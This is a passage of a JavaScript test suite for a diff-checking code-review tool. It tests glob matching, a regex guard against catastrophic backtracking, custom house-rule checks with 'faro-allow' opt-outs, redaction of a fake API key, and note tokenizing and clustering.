import assert from "node:assert/strict";
import { execFileSync } from "node:child_process";
import { mkdir, mkdtemp, readFile, readdir, realpath, rm, writeFile } from "node:fs/promises";
import { tmpdir } from "node:os";
import { dirname, join } from "node:path";
import { fileURLToPath, pathToFileURL } from "node:url";
const root = process.argv[2] ?? fileURLToPath(new URL("..", import.meta.url)).replace(/[\\/]$/, "");
const load = (p) => import(pathToFileURL(root + p).href);
const H = await load("/shared/house.ts");
const HC = await load("/shared/hardchecks.ts");
const C = await load("/shared/contracts.ts");
const { parseProjectConfig } = await load("/server/project.ts");
const { ES_HOUSE: ES } = await load("/client/i18n/house.ts");

// A fake key is built from two halves, so this file holds no key of its own.
const FAKE_KEY = "sk-" + "ant-api03-" + "abcdefghij1234567890ABCDEFGH";

// A one-hunk diff of one file, as `git diff --unified=0` writes it: the added lines start at line `now`.
const hunk = (path, added, { removed = [], old = 1, now = 1 } = {}) =>
  [`diff --git a/${path} b/${path}`, "index 1111111..2222222", `--- a/${path}`, `+++ b/${path}`, `@@ -${old},${removed.length} +${now},${added.length} @@`, ...removed.map((l) => `-${l}`), ...added.map((l) => `+${l}`)].join("\n") + "\n";
const newFile = (path, lines) => [`diff --git a/${path} b/${path}`, "new file mode 100644", "index 0000000..2222222", "--- /dev/null", `+++ b/${path}`, `@@ -0,0 +1,${lines.length} @@`, ...lines.map((l) => `+${l}`)].join("\n") + "\n";
const files = (...parts) => HC.parseDiff(parts.join(""));

// ── Globs: **, *, ? and {a,b} ──
{
  const m = (glob, path) => H.compileGlob(glob)?.test(path);
  // `**` is any number of folders; `src/**` is everything under src.
  assert.equal(m("src/**", "src/a.ts"), true);
  assert.equal(m("src/**", "src/deep/er/a.ts"), true);
  assert.equal(m("src/**", "lib/a.ts"), false);
  assert.equal(m("src/**", "xsrc/a.ts"), false);
  assert.equal(m("src/**", "other/src/a.ts"), false, "a glob with a slash starts at the project's top");
  assert.equal(m("**/*.test.*", "a.test.ts"), true);
  assert.equal(m("**/*.test.*", "src/x/a.test.tsx"), true);
  assert.equal(m("**/*.test.*", "src/a.ts"), false);
  assert.equal(m("**", "any/thing/at/all.ts"), true);
  assert.equal(m("src/**/*.ts", "src/a.ts"), true, "zero folders in between");
  assert.equal(m("src/**/*.ts", "src/x/y/a.ts"), true);
  assert.equal(m("src/**/*.ts", "src/a.js"), false);
  assert.equal(m("src/**/**/*.ts", "src/a/b/c.ts"), true, "repeated ** is one");
  // `*` stays inside a folder name; `?` is one character of it.
  assert.equal(m("src/*.ts", "src/a.ts"), true);
  assert.equal(m("src/*.ts", "src/x/a.ts"), false);
  assert.equal(m("src/?.ts", "src/a.ts"), true);
  assert.equal(m("src/?.ts", "src/ab.ts"), false);
  assert.equal(m("src/?.ts", "src//.ts"), false, "? is never a slash");
  assert.equal(m("a**b", "axxb"), true, "** that isn't a whole folder name is *");
  assert.equal(m("a**b", "ax/xb"), false);
  // A glob with no slash matches a name at any depth, like a .gitignore line.
  assert.equal(m("*.ts", "a.ts"), true);
  assert.equal(m("*.ts", "src/deep/a.ts"), true);
  assert.equal(m("Makefile", "pkg/Makefile"), true);
  assert.equal(m("Makefile", "pkg/Makefile.bak"), false);
  assert.equal(m("/Makefile", "pkg/Makefile"), false, "a leading slash is the project's top");
  assert.equal(m("/Makefile", "Makefile"), true);
  assert.equal(m("./src/**", "src/a.ts"), true);
  assert.equal(m("src/", "src/a/b.ts"), true, "a folder");
  // {a,b}: choices, nested and with slashes.
  assert.equal(m("*.{ts,tsx}", "a.tsx"), true);
  assert.equal(m("*.{ts,tsx}", "a.ts"), true);
  assert.equal(m("*.{ts,tsx}", "a.js"), false);
  assert.equal(m("*.{ts,tsx}", "a.tsxx"), false);
  assert.equal(m("{src,lib}/**", "lib/a.ts"), true);
  assert.equal(m("{src,lib}/**", "app/a.ts"), false);
  assert.equal(m("src/{a,b/c}/x.ts", "src/b/c/x.ts"), true);
  assert.equal(m("src/{a,b/c}/x.ts", "src/b/x.ts"), false);
  assert.equal(m("{a,{b,c}}/x", "c/x"), true);
  assert.equal(m("src/{*.test,*.spec}.ts", "src/a.spec.ts"), true);
  // Characters that mean something to a regular expression are only themselves.
  assert.equal(m("a.b", "a.b"), true);
  assert.equal(m("a.b", "axb"), false);
  assert.equal(m("src/(x)+/a.ts", "src/(x)+/a.ts"), true);
  assert.equal(m("src/[ab]/x", "src/[ab]/x"), true, "no character classes: [ is [");
  assert.equal(m("src/[ab]/x", "src/a/x"), false);
  // Braces that don't pair are plain characters.
  assert.equal(m("a{b", "a{b"), true);
  assert.equal(m("a}b", "a}b"), true);
  assert.equal(m("a,b", "a,b"), true);
  // Windows separators are slashes.
  assert.equal(m("src\\**", "src/a.ts"), true);
  assert.equal(H.inScope("src\\a.ts", [H.compileGlob("src/**")], []), true);
  // Limits: empty, over 200 characters, more than 3 star runs (a `**` is one), braces nested 4 deep.
  assert.equal(H.compileGlob(""), null);
  assert.equal(H.compileGlob("   "), null);
  assert.equal(H.compileGlob("x".repeat(201)), null);
  assert.ok(H.compileGlob("x".repeat(200)));
  assert.equal(H.compileGlob("*a*b*c*d*"), null, "four star runs: the old eight-star matcher was a ReDoS");
  assert.ok(H.compileGlob("*a*b*c"));
  assert.ok(H.compileGlob("**/*.test.*"), "a globstar and two stars are three runs");
  assert.equal(H.compileGlob("{{{{a}}}}"), null);
  assert.ok(H.compileGlob("{{{a}}}"));
  assert.equal(H.compileGlob("a\u0000b"), null);
  // Scope: the paths it matches, minus the excluded; no paths means every file.
  const g = (...list) => list.map((x) => H.compileGlob(x));
  assert.equal(H.inScope("src/a.ts", [], []), true);
  assert.equal(H.inScope("src/a.test.ts", g("src/**"), g("**/*.test.*")), false);
  assert.equal(H.inScope("src/a.ts", g("src/**"), g("**/*.test.*")), true);
  assert.equal(H.inScope("lib/a.ts", g("src/**", "app/**"), []), false);
  assert.equal(H.inScope("app/a.ts", g("src/**", "app/**"), []), true);
  assert.equal(H.inScope("x/".repeat(600), [], []), false, "a path over 1000 characters is skipped");
  // Windows separators, `.` and `..` are normalized before scope matching.
  assert.equal(H.inScope("src\\deep\\a.ts", g("src/**"), []), true);
  assert.equal(H.inScope("src\\a.test.ts", g("src/**"), g("**/*.test.*")), false);
  assert.equal(H.inScope(".\\src\\a.ts", g("src/**"), []), true);
  assert.equal(H.inScope("src\\..\\lib\\a.ts", g("src/**"), []), false, "a path that climbs out of src is not in src");
  assert.equal(H.inScope("SRC\\a.ts", g("src/**"), []), false, "paths and globs stay case-sensitive");
  // The matcher never backtracks: three stars against a 1,000-character near miss is instant.
  const hostile = H.compileGlob("*a*a*x");
  assert.ok(hostile);
  const started = Date.now();
  assert.equal(hostile.test("a".repeat(1000)), false);
  assert.ok(Date.now() - started < 500, `non-backtracking glob (${Date.now() - started} ms)`);
}

// ── The pattern guard: what can run away on a long line is refused ──
{
  const refused = {
    "(a+)+": "nested",
    "(.*)*": "repeat",
    "(\\w+\\s?)*": "nested",
    "^(a+)+$": "nested",
    "(?:a+)+": "nested",
    "(?:\\w+\\s*)+$": "nested",
    "([a-z]+)*\\d": "nested",
    "(a+){2,}": "nested",
    "(.+)+": "nested",
    "(?<n>a+)+": "nested",
    "((a+)b?)+": "nested",
    "(\\d+|\\w+)*": "nested",
    "(\\s*,\\s*)+": "nested",
    "(?:.*a){10,}": "nested",
    "(a?a)+b": "nested",
    "(\\w+=\\w+&?)*x": "nested",
    "x(\\w+\\s*)*y": "nested",
    "(a{1,50}){1,50}": "nested",
    "(a|a)*": "alternation",
    "(a|aa)+": "alternation",
    "(a|b|ab)+": "alternation",
    "(\\w|\\d)+": "alternation",
    "(.|\\s)*": "alternation",
    "(a*)*": "repeat",
    "(a|b*)+": "repeat",
    "(a|)+": "repeat",
    "(a?){30}a{30}": "repeat",
    "(x+x+)+y": "adjacent",
    "\\s*\\s*x": "adjacent",
    ".*.*.*x": "adjacent",
    "\\w+\\d+\\w+x": "adjacent",
    "a.*b.*c.*d.*e.*f.*g.*h": "many",
    "(\\1)": "backref",
    "\\k<n>": "backref",
    "x*": "empty-match",
    "^$": "empty-match",
    "a|": "empty-match",
    "\\b": "empty-match",
    "[": "invalid",
    "(": "invalid",
    ")": "invalid",
    "a{2,1}": "invalid",
    "*a": "invalid",
  };
  for (const [pattern, why] of Object.entries(refused)) assert.deepEqual(H.checkPattern(pattern), { ok: false, why }, pattern);
  const fine = [
    "console\\.log\\(",
    "lodash",
    "\\bTODO\\b",
    "(foo|bar)+",
    "(foo|bar|baz)",
    "(?:ab|ac)+",
    "(a|b)+",
    "([a-z]|[0-9])+",
    "foo(\\.\\w+)*",
    "(\\d+\\.){3}\\d+",
    "(\\d{1,3}\\.){3}\\d{1,3}",
    "(\\w+,)+",
    "(\\d+\\.\\d+;)*x",
    "x(\\s*,\\s*\\w+)*",
    "(?:\\s+\\w+)*;",
    '"(?:[^"\\\\]|\\\\.)*"',
    "^(?:[a-z0-9]+-)*[a-z0-9]+$",
    "[A-Z][a-z]+(?:[A-Z][a-z]+)+",
    "\\w{1,20}",
    "\\d{3}-\\d{4}",
    "[a-z]+-[a-z]+",
    "\\d+\\.\\d+",
    "foo.*bar",
    "foo.*bar.*baz",
    "\\b(?:foo|bar)\\b.*\\bbaz\\b",
    "from ['\"]lodash(/.*)?['\"]",
    "^\\s*import\\s+\\S.*from\\s+['\"]lodash['\"]",
    "^(?!.*test).*console",
    "(?<!\\.)\\bfetch\\(",
    "\\$\\{[^}]*\\}",
    "toFixed\\(\\d*\\)",
    "price\\s*\\*\\s*100",
    "async\\s+function\\s*\\*?\\s*\\w*",
    "useState\\(\\s*\\)",
    "\\u00e9\\x41\\cJ",
    "[\\w.-]+@[\\w.-]+",
    "a{2,}b",
  ];
  for (const pattern of fine) assert.deepEqual(H.checkPattern(pattern), { ok: true }, pattern);
  // Every one that is accepted is quick on the lines that hurt the others.
  const long = ["a".repeat(2000), " ".repeat(2000), "1.".repeat(1000), "foo".repeat(660), "a,".repeat(1000), "x" + " ,".repeat(998), "foo.bar".repeat(280), "Ab".repeat(1000), "1.2;".repeat(500), "a-".repeat(1000)];
  const start = Date.now();
  for (const pattern of fine) {
    const re = H.compilePattern(pattern);
    assert.ok(re, pattern);
    for (const line of long) re.exec(line);
  }
  assert.ok(Date.now() - start < 5000, `accepted patterns are quick (${Date.now() - start} ms)`);
  // Length, text, line breaks.
  assert.deepEqual(H.checkPattern("a".repeat(200)), { ok: true });
  assert.deepEqual(H.checkPattern("a".repeat(201)), { ok: false, why: "long" });
  assert.deepEqual(H.checkPattern(""), { ok: false, why: "empty" });
  assert.deepEqual(H.checkPattern(5), { ok: false, why: "type" });
  assert.deepEqual(H.checkPattern(null), { ok: false, why: "type" });
  assert.deepEqual(H.checkPattern("a\nb"), { ok: false, why: "control" });
  assert.deepEqual(H.checkPattern("a\u0000b"), { ok: false, why: "control" });
  // Groups nested too deep are refused, not walked.
  assert.deepEqual(H.checkPattern("(".repeat(14) + "a" + ")".repeat(14)), { ok: false, why: "deep" });
  assert.deepEqual(H.checkPattern("(".repeat(10) + "a" + ")".repeat(10)), { ok: true });
  // Flags: i, m and s, each once. Never g or y (Faro adds what it needs), nor the unicode flags.
  for (const flags of ["", "i", "m", "s", "im", "is", "ims", "msi"]) assert.deepEqual(H.checkPattern("todo", flags), { ok: true }, flags);
  for (const flags of ["g", "y", "u", "v", "d", "gi", "ig", "ii", "mm", "x", " i", "i ", 1, null]) assert.deepEqual(H.checkPattern("todo", flags), { ok: false, why: "flags" }, String(flags));
  // The `i` flag counts when telling whether alternatives clash: `a|A` is the same text twice.
  assert.deepEqual(H.checkPattern("(a|A)+", "i"), { ok: false, why: "alternation" });
  assert.deepEqual(H.checkPattern("(a|A)+"), { ok: true });
  // A guard-approved pattern is compiled without g or y.
  const re = H.compilePattern("todo", "i");
  assert.equal(re.global, false);
  assert.equal(re.sticky, false);
  assert.equal(re.flags, "i");
  assert.equal(H.compilePattern("(a+)+"), null);
  assert.equal(H.compilePattern("todo", "g"), null);
  // Each refusal has its sentence.
  for (const why of new Set(Object.values(refused))) assert.ok(H.PATTERN_WHY[why] && H.PATTERN_WHY[why].endsWith("."), why);
  for (const why of ["type", "empty", "long", "control", "flags", "deep"]) assert.ok(H.PATTERN_WHY[why], why);
}

// ── Config validation: `checks` ──
{
  const good = { name: "No console.log in src", pattern: "console\\.log\\(", paths: ["src/**"], exclude: ["**/*.test.*"], message: "Use log() from src/log.ts", flags: "i" };
  const refused = [];
  assert.deepEqual(H.readChecks([good], refused), [good]);
  assert.deepEqual(refused, []);
  // The defaults: every file, nothing excluded, no message, no flags.
  assert.deepEqual(H.readChecks([{ name: " Bare ", pattern: "x\\d" }], refused), [{ name: "Bare", pattern: "x\\d", flags: "", paths: [], exclude: [], message: "" }]);
  assert.deepEqual(H.readChecks(undefined, refused), []);
  assert.deepEqual(H.readChecks(null, refused), []);
  assert.deepEqual(refused, []);
  const bad = (entry, field) => {
    const r = [];
    assert.deepEqual(H.readChecks([entry], r), [], JSON.stringify(entry));
    assert.deepEqual(r, [`checks[0]${field ? `.${field}` : ""}`], JSON.stringify(entry));
  };
  bad(null);
  bad("console.log");
  bad(["a"]);
  bad({ pattern: "x\\d" }, "name");
  bad({ name: "", pattern: "x\\d" }, "name");
  bad({ name: "  ", pattern: "x\\d" }, "name");
  bad({ name: 5, pattern: "x\\d" }, "name");
  bad({ name: "n".repeat(61), pattern: "x\\d" }, "name");
  bad({ name: "two\nlines", pattern: "x\\d" }, "name");
  assert.equal(H.readChecks([{ name: "n".repeat(60), pattern: "x\\d" }], []).length, 1);
  bad({ name: "a" }, "pattern");
  bad({ name: "a", pattern: 5 }, "pattern");
  bad({ name: "a", pattern: "(a+)+" }, "pattern");
  bad({ name: "a", pattern: "[" }, "pattern");
  bad({ name: "a", pattern: "x".repeat(201) }, "pattern");
  bad({ name: "a", pattern: "x\\d", flags: "g" }, "flags");
  bad({ name: "a", pattern: "x\\d", flags: "y" }, "flags");
  bad({ name: "a", pattern: "x\\d", flags: "ii" }, "flags");
  bad({ name: "a", pattern: "x\\d", flags: 3 }, "flags");
  assert.equal(H.readChecks([{ name: "a", pattern: "x\\d", flags: "ims" }], []).length, 1);
  bad({ name: "a", pattern: "x\\d", paths: "src/**" }, "paths");
  bad({ name: "a", pattern: "x\\d", paths: [""] }, "paths");
  bad({ name: "a", pattern: "x\\d", paths: [5] }, "paths");
  bad({ name: "a", pattern: "x\\d", paths: Array.from({ length: 21 }, (_, i) => `d${i}/**`) }, "paths");
  bad({ name: "a", pattern: "x\\d", exclude: ["x".repeat(201)] }, "exclude");
  bad({ name: "a", pattern: "x\\d", exclude: "no" }, "exclude");
  assert.equal(H.readChecks([{ name: "a", pattern: "x\\d", paths: Array.from({ length: 20 }, (_, i) => `d${i}/**`) }], []).length, 1);
  bad({ name: "a", pattern: "x\\d", message: 5 }, "message");
  bad({ name: "a", pattern: "x\\d", message: "x".repeat(201) }, "message");
  bad({ name: "a", pattern: "x\\d", message: "two\nlines" }, "message");
  assert.equal(H.readChecks([{ name: "a", pattern: "x\\d", message: "x".repeat(200) }], []).length, 1);
  // Not a list at all.
  const r = [];
  assert.deepEqual(H.readChecks({ name: "a", pattern: "x\\d" }, r), []);
  assert.deepEqual(r, ["checks"]);
  // One bad entry doesn't take the others with it; a repeated name (the name is what faro-allow says) is refused.
  const mixed = [];
  const kept = H.readChecks([{ name: "One", pattern: "one\\d" }, { name: "Two", pattern: "(a+)+" }, { name: "one", pattern: "other\\d" }, { name: "Three", pattern: "three\\d" }], mixed);
  assert.deepEqual(kept.map((c) => c.name), ["One", "Three"]);
  assert.deepEqual(mixed, ["checks[1].pattern", "checks[2].name"]);
  // At most 20: a twenty-first is ignored and named once.
  const many = [];
  const twenty = H.readChecks(Array.from({ length: 25 }, (_, i) => ({ name: `check ${i}`, pattern: `word${i}x` })), many);
  assert.equal(twenty.length, 20);
  assert.deepEqual(many, ["checks[20]"]);
  // Through the config: the key is read next to the others, and what is refused is named.
  const cfg = parseProjectConfig(JSON.stringify({ rules: ["Be kind"], check: "npm test", checks: [good, { name: "Bad", pattern: "(a+)+" }, { name: "Worse", pattern: "x\\d", flags: "g" }] }));
  assert.deepEqual(cfg.checks, [good]);
  assert.deepEqual(cfg.refused, ["checks[1].pattern", "checks[2].flags"]);
  assert.deepEqual(cfg.rules, ["Be kind"]);
  assert.equal(cfg.check, "npm test");
  assert.deepEqual(parseProjectConfig("{}").checks, []);
  assert.deepEqual(parseProjectConfig('{"checks":"nope"}').refused, ["checks"]);
  assert.deepEqual(parseProjectConfig('{"checks":{}}').checks, []);
  // A config written by Faro 1.12 to 1.16 has no checks and reads as before.
  assert.deepEqual(parseProjectConfig('{"rules":["a"],"snippets":[]}').checks, []);
}

// ── Running the checks on the lines a diff adds ──
{
  const check = { name: "No console.log in src", pattern: "console\\.log\\(", flags: "", paths: ["src/**"], exclude: ["**/*.test.*"], message: "Use log() from src/log.ts" };
  const run = (diff, checks = [check], opts) => H.runChecks(diff, checks, opts);
  const hit = (path, line, text = "console.log(x)") => ({ check: check.name, path, line, text, message: check.message });

  // A finding has the check's name, the path, the line number, the line and the message.
  let diff = files(hunk("src/a.ts", ["const a = 1;", "  console.log(a);", "return a;"], { now: 10 }));
  assert.deepEqual(run(diff), [hit("src/a.ts", 11, "console.log(a);")]);
  // Only added lines; removed ones don't count.
  assert.deepEqual(run(files(hunk("src/a.ts", ["clean();"], { removed: ["console.log(old);"], now: 4, old: 4 }))), []);
  // Scope: paths, exclude; a deleted file has no added lines.
  assert.deepEqual(run(files(hunk("lib/a.ts", ["console.log(a);"]))), [], "outside paths");
  assert.deepEqual(run(files(hunk("src/a.test.ts", ["console.log(a);"]))), [], "excluded");
  assert.equal(run(files(hunk("src/deep/er/a.ts", ["console.log(a);"]))).length, 1);
  assert.deepEqual(run(files(`diff --git a/src/gone.ts b/src/gone.ts\ndeleted file mode 100644\nindex 1111111..0000000\n--- a/src/gone.ts\n+++ /dev/null\n@@ -1,1 +0,0 @@\n-console.log(a);\n`)), []);
  // A new file is all added lines.
  assert.deepEqual(run(files(newFile("src/new.ts", ["const a = 1;", "console.log(a);"]))).map((f) => [f.path, f.line]), [["src/new.ts", 2]]);
  // No paths: every file. Comments count too: a rule about code in comments is the author's call.
  const anywhere = { ...check, paths: [], exclude: [] };
  assert.equal(run(files(hunk("lib/a.ts", ["// console.log(a) was here", "/* console.log(b) */", "# console.log(c)"])), [anywhere]).length, 3);
  // Flags: i makes it case-blind; none is exact.
  assert.equal(run(files(hunk("src/a.ts", ["CONSOLE.LOG(a)"]))).length, 0);
  assert.equal(run(files(hunk("src/a.ts", ["CONSOLE.LOG(a)"])), [{ ...check, flags: "i" }]).length, 1);
  // Findings come in the order of the checks, then the files, then the lines.
  const second = { name: "No TODO", pattern: "TODO", flags: "", paths: [], exclude: [], message: "" };
  const order = run(files(hunk("src/b.ts", ["TODO a", "console.log(1)"]), hunk("src/a.ts", ["console.log(2)"])), [second, check]);
  assert.deepEqual(order.map((f) => `${f.check}:${f.path}:${f.line}`), ["No TODO:src/b.ts:1", "No console.log in src:src/b.ts:2", "No console.log in src:src/a.ts:1"]);
  assert.equal(order[0].message, "", "a check with no message has none");
  // A check that can't run (a pattern the guard refuses) is skipped, never thrown.
  assert.deepEqual(run(files(hunk("src/a.ts", ["aaaa"])), [{ ...check, pattern: "(a+)+" }]), []);
  assert.deepEqual(run(files(hunk("src/a.ts", ["aaaa"])), [{ ...check, pattern: "a", paths: [""] }]), []);

  // faro-allow: on the line, or on the line above (an added line, or what `above` says for one that wasn't added).
  const allow = (lines, opts) => run(files(hunk("src/a.ts", lines, { now: 5 })), [check], opts).map((f) => f.line);
  assert.deepEqual(allow(["console.log(a); // faro-allow: No console.log in src"]), []);
  assert.deepEqual(allow(["console.log(a); // FARO-ALLOW: no console.LOG in src, it is a CLI"]), [], "any case, with a reason after");
  assert.deepEqual(allow(["console.log(a); /* faro-allow: No console.log in src */"]), []);
  assert.deepEqual(allow(["// faro-allow: No console.log in src", "console.log(a);"]), [], "the line above");
  assert.deepEqual(allow(["// faro-allow: No console.log in src", "", "console.log(a);"]), [7], "two lines above is too far");
  assert.deepEqual(allow(["console.log(a);", "// faro-allow: No console.log in src"]), [5], "the line below is not the line above");
  assert.deepEqual(allow(["// faro-allow: Other check", "console.log(a);"]), [6], "another check's name opts out of nothing");
  assert.deepEqual(allow(["// faro-allow: No console", "console.log(a);"]), [6], "a shorter name isn't this check");
  assert.deepEqual(allow(["// faro-allow: No console.log in src tests are fine", "console.log(a);"]), [], "the name, then the reason");
  assert.deepEqual(allow(["// faro-allow: Other check, No console.log in src", "console.log(a);"]), [], "a list");
  assert.deepEqual(allow(["// faro-allow:No console.log in src", "console.log(a);"]), [], "no space after the colon");
  assert.deepEqual(allow(["// faro-allow", "console.log(a);"]), [6], "no colon, no opt-out");
  assert.deepEqual(allow(["console.log(a);"], { above: (path, line) => (path === "src/a.ts" && line === 4 ? "  // faro-allow: No console.log in src" : null) }), [], "the line above that was there before");
  assert.deepEqual(allow(["console.log(a);"], { above: () => "nothing here" }), [5]);
  assert.equal(H.allows("x // faro-allow: A, B, C", "B"), true);
  assert.equal(H.allows("x // faro-allow: A;B", "B"), true);
  assert.equal(H.allows("<!-- faro-allow: A -->", "A"), true);
  assert.equal(H.allows("x // faro-allow: AB", "A"), false);
  assert.equal(H.allows("x // faro-allow: A-B", "A"), false);
  assert.equal(H.allows("x // faro-allow: No console.log in src", "No", ["No", "No console.log in src"]), false, "the longest check name owns the opt-out");
  assert.equal(H.allows("x // faro-allow: No console.log in src", "No console.log in src", ["No", "No console.log in src"]), true);
  assert.equal(H.allows("no marker", "A"), false);

  // Lines are cut to 2,000 characters before matching.
  const pad = (n) => "x".repeat(n);
  // Words, not one long run of letters: a long run is masked as a blob when it is shown.
  const words = (n) => "word ".repeat(Math.ceil(n / 5)).slice(0, n);
  assert.equal(run(files(hunk("src/a.ts", [`${pad(1980)}console.log(a)`]))).length, 1, "a match inside the first 2,000");
  assert.equal(run(files(hunk("src/a.ts", [`${pad(2100)}console.log(a)`]))).length, 0, "a match past it isn't read");
  assert.equal(run(files(hunk("src/a.ts", [`${pad(1995)}console.log(a)`]))).length, 0, "cut in the middle of the match");

  // The line shown is redacted and cut to 160 characters, with the match in view.
  const key = run(files(hunk("src/a.ts", [`const k = "${FAKE_KEY}"; console.log(k);`])));
  assert.equal(key.length, 1);
  assert.ok(!key[0].text.includes(FAKE_KEY) && !key[0].text.includes("abcdefghij1234567890"), "the key is masked");
  assert.match(key[0].text, /\[key\]/);
  const wide = run(files(hunk("src/a.ts", [`${words(300)}console.log(here) ${words(300)}`])))[0];
  assert.ok(wide.text.length <= H.SHOWN_LINE, `cut to ${H.SHOWN_LINE}`);
  assert.ok(wide.text.includes("console.log(here)"), "the match is in view");
  assert.ok(wide.text.startsWith("\u2026"), "it says it starts later");
  const early = run(files(hunk("src/a.ts", [`console.log(here) ${words(400)}`])))[0];
  assert.equal(early.text.length, H.SHOWN_LINE);
  assert.ok(early.text.startsWith("console.log(here)"));
  assert.equal(H.showLine("   indented();   "), "indented();");
  assert.ok(H.showLine("a".repeat(5000)).length <= H.SHOWN_LINE);
  // A key split by the cut can't leak: the whole line is masked first.
  const edge = H.showLine(`${words(150)}${FAKE_KEY}`, 0);
  assert.ok(!edge.includes("abcdefghij"), "no part of the key");

  // A long diff is cut off by the clock, and by the most findings kept.
  const noisy = files(hunk("src/big.ts", Array.from({ length: 500 }, (_, i) => `console.log(${i})`)));
  assert.equal(run(noisy, [check], { max: 7 }).length, 7);
  let ticks = 0;
  const some = run(noisy, [check], { budgetMs: 10, clock: () => ++ticks * 6 });
  assert.ok(some.length > 0 && some.length < 500, `stopped early (${some.length})`);
  assert.equal(run(noisy, [check]).length, 400, "400 findings at most by default");

  // By check, as the card shows them; and the line for Checked by Faro.
  const found = [hit("src/a.ts", 1), hit("src/b.ts", 2), { ...hit("src/c.ts", 3), check: "No TODO", message: "" }];
  const groups = H.groupFindings(found, [second, check, { name: "None found", message: "" }]);
  assert.deepEqual(groups.map((g) => [g.check, g.total]), [["No TODO", 1], [check.name, 2]], "in the order of the checks; a check with nothing found isn't listed");
  assert.deepEqual(groups[1].findings, [{ path: "src/a.ts", line: 1, text: "console.log(x)" }, { path: "src/b.ts", line: 2, text: "console.log(x)" }]);
  assert.equal(H.groupFindings(Array.from({ length: 40 }, (_, i) => hit("src/a.ts", i + 1)), [check], 30)[0].findings.length, 30);
  assert.equal(H.groupFindings(Array.from({ length: 40 }, (_, i) => hit("src/a.ts", i + 1)), [check], 30)[0].total, 40);
  assert.equal(H.houseLine([]), null);
  assert.equal(H.houseLine([hit("a", 1), hit("b", 2)]), "House checks: 2 found (No console.log in src: 2)");
  assert.equal(H.houseLine([hit("a", 1), { ...hit("b", 2), check: "No TODO" }, { ...hit("c", 3), check: "No TODO" }]), "House checks: 3 found (No TODO: 2, No console.log in src: 1)");
  assert.equal(
    H.houseLine(["A", "B", "C", "D", "E", "F"].map((check, i) => ({ check, path: "p", line: i + 1 }))),
    "House checks: 6 found (A: 1, B: 1, C: 1, D: 1, and 2 more)",
  );

  // The one line an agent gets, the same for the same config; and what "Tell the agent" sends.
  assert.equal(H.houseNote([]), null);
  assert.equal(
    H.houseNote([{ name: "No console.log in src", message: "Use log() from src/log.ts" }, { name: "No lodash", message: "" }]),
    "Faro checks your diff for these house rules: No console.log in src (Use log() from src/log.ts); No lodash. A line that has to break one can say `faro-allow: <check name>` in a comment on it.",
  );
  assert.match(H.houseNote(Array.from({ length: 12 }, (_, i) => ({ name: `n${i}`, message: "" }))), /; n7; and 4 more\./);
  assert.equal(H.tellText([]), null);
  const tell = H.tellText([hit("src/a.ts", 3, "console.log(a)"), hit("src/b.ts", 9, "console.log(b)"), { ...hit("src/c.ts", 1, "TODO later"), check: "No TODO", message: "" }]);
  assert.match(tell, /^Faro checked the lines this branch adds against the house rules in \.faro\/config\.json and found these:/);
  assert.match(tell, /^No console\.log in src: Use log\(\) from src\/log\.ts$/m);
  assert.match(tell, /^ {2}src\/a\.ts:3 {2}console\.log\(a\)$/m);
  assert.match(tell, /^No TODO$/m);
  assert.match(tell, /`faro-allow: <check name>`/);
  assert.ok(H.tellText(Array.from({ length: 30 }, (_, i) => hit("src/a.ts", i + 1))).includes("and 20 more"), "ten lines of a check at most");
  assert.ok(H.tellText(Array.from({ length: 200 }, (_, i) => ({ ...hit("src/a.ts", i + 1), check: `check ${i}` })), 1000).length <= 1000);
  assert.equal(H.signatureOf([hit("src/a.ts", 3)]), "No console.log in src\u0000src/a.ts\u00003");
  assert.notEqual(H.signatureOf([hit("src/a.ts", 3)]), H.signatureOf([hit("src/a.ts", 4)]));
}

// ── Tokens: lower case, no punctuation, stop words in two languages, crude stems, code spans kept ──
{
  const all = (text) => [...H.tokenize(text).all].sort();
  // English: stop words and punctuation go, -ing, -ed, -s and -es come off, the code span is a token of its own.
  assert.deepEqual(all("Please use `console.log` instead of logging, it's the Logger!"), ["`console.log`", "log", "logg"]);
  assert.deepEqual(all("Files, logs and classes; logged"), ["class", "fil", "log"].sort());
  // Spanish: stop words, accents, -s, -es.
  assert.deepEqual(all("No uses las funciones antiguas, por favor"), ["antigua", "funcion"]);
  assert.deepEqual(all("Debería evitar los errores del catálogo"), ["catalogo", "error", "evit"]);
  assert.equal(H.stem("files"), H.stem("file"));
  assert.equal(H.stem("logging"), H.stem("log"));
  assert.equal(H.stem("logged"), H.stem("logs"));
  assert.equal(H.stem("funciones"), H.stem("funcion"));
  assert.equal(H.stem("classes"), "class");
  assert.equal(H.stem("class"), "class");
  assert.equal(H.stem("installed"), "install");
  assert.equal(H.stem("2026"), "2026");
  assert.equal(H.stem("is"), "is");
  // Spans keep their case apart from the token, which is lower case and collapses spaces; two spans are two tokens.
  assert.deepEqual([...H.tokenize("Wrap `Money.of( 5 )` and `x`").spans].sort(), ["`money.of( 5 )`", "`x`"].sort());
  assert.deepEqual(H.codeSpans("Use `a` and `b c`, not `a`"), ["a", "b c"]);
  assert.deepEqual(H.codeSpans("no code here"), []);
  assert.deepEqual(H.codeSpans("an `unclosed span"), []);
  // The words of a span aren't words too.
  assert.ok(!H.tokenize("Use `console.log`").all.has("console"));
  // Nothing left: an empty note.
  assert.equal(H.tokenize("ok, please! :)").all.size, 0);
}

// ── Clustering: which notes are the same note ──
{
  const tok = (text) => H.tokenize(text);
  const same = (a, b) => H.closeness(tok(a), tok(b)) > 0;
  // Words alike enough (Jaccard 0.45 or more), in any order and phrasing.
  assert.equal(same("Use log() instead of console.log", "Don't use console.log, use log()"), true);
  assert.equal(same("Money is integer cents, never floats", "Never use floats for money, integer cents only"), true);
  assert.equal(same("Add a test for the parser", "Please add tests for the parser"), true);
  assert.equal(same("Rename this variable", "Add a test for the parser"), false);
  assert.equal(same("Handle the null case here", "Rename this variable to something clearer"), false);
  assert.ok(Math.abs(H.jaccard(new Set(["a", "b", "c"]), new Set(["b", "c", "d"])) - 0.5) < 1e-9);
  // Just under 0.45 is not enough: 4 shared of 9 (0.444) against 5 of 11 (0.4545).
  const set = (n, shared, tag) => ({ all: new Set([...Array.from({ length: shared }, (_, i) => `s${i}`), ...Array.from({ length: n - shared }, (_, i) => `${tag}${i}`)]), spans: new Set() });
  assert.equal(H.closeness(set(6, 4, "a"), set(7, 4, "b")), 0, "4 of 9");
  assert.ok(H.closeness(set(8, 5, "a"), set(8, 5, "b")) > 0, "5 of 11");
  // A shared code span is enough, whatever the words.
  assert.equal(same("`user.id` can be undefined on this path", "Wrap this in try/catch; `user.id` again"), true);
  assert.equal(same("`user.id` can be undefined", "`user.name` can be undefined"), false, "different code, and one word in common is not enough");
